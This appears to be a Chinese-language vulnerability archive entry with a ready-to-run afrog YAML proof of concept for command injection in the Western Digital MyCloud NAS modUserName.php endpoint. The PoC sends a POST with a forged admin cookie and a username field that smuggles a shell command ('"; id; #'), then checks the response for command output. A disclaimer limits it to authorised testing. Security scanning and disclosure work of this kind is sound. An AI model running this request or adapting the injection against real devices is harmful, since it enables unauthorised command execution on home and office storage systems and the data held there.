---
title: 'wd-nas-modusername-rce: 西部数码NAS modUserName.php接口存在命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 西部数码NAS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wd-nas-modusername-rce.yaml
biupoc_url: https://poc.biu.life/ti/pn5_rVfbEtHZiTRq9rVBot4p9mKi9BhyCiUYmcpeJzxsl8aaE-F3VsikinerJkVObH44nLKHlMTDUFeM2rm2R4qXItvnUil4YnRu4hozaUNyBbKvhY-7N7ULUxCJQ2WWyXEAb3eQAy8371SP9Is
references:
- https://mrxn.net/jswz/west-nas-modUserName-rce.html
- https://cn-sec.com/archives/4741045.html
- https://wiki.exploitee.rs/index.php/Western_Digital_MyCloud
- https://mrxn.net/tag/rce/page/4
- https://www.anquanke.com/post/id/161579
- https://zhuanlan.zhihu.com/p/66786128
---

# wd-nas-modusername-rce: 西部数码NAS modUserName.php接口存在命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pn5_rVfbEtHZiTRq9rVBot4p9mKi9BhyCiUYmcpeJzxsl8aaE-F3VsikinerJkVObH44nLKHlMTDUFeM2rm2R4qXItvnUil4YnRu4hozaUNyBbKvhY-7N7ULUxCJQ2WWyXEAb3eQAy8371SP9Is) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：西部数码NAS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Western Digital MyCloud NAS是一款网络附加存储设备,旨在提供集中存储和共享解决方案。它允许用户在家中或办公室通过网络访问文件,支持多种设备的备份和共享。西部数码NAS modUserName.php接口存在命令执行漏洞

## PoC

```yaml
id: wd-nas-modusername-rce

info:
  name: 西部数码NAS modUserName.php接口存在命令执行漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    Western Digital MyCloud NAS是一款网络附加存储设备,旨在提供集中存储和共享解决方案。它允许用户在家中或办公室通过网络访问文件,支持多种设备的备份和共享。西部数码NAS modUserName.php接口存在命令执行漏洞
  reference:
    - https://mp.weixin.qq.com/s/P4g63IEhe-047Y7EjerKPg
  tags: WD,nas,rce
  created: 2025/08/21

rules:
  r0:
    request:
      method: POST
      path: /web/php/modUserName.php
      headers:
        Cookie: username=test; isAdmin=1
      body: |
        oldName=someuser&username=newuser"; id; #
    expression: >-
      response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.raw)
expression: r0()
```

独立文件：[`pocs/2025/2025_wd-nas-modusername-rce-西部数码nas-modusername-php接口存在命令执行漏洞.yaml`](../../pocs/2025/2025_wd-nas-modusername-rce-西部数码nas-modusername-php接口存在命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wd-nas-modusername-rce.yaml
- https://mrxn.net/jswz/west-nas-modUserName-rce.html
- https://cn-sec.com/archives/4741045.html
- https://wiki.exploitee.rs/index.php/Western_Digital_MyCloud
- https://mrxn.net/tag/rce/page/4
- https://www.anquanke.com/post/id/161579
- https://zhuanlan.zhihu.com/p/66786128
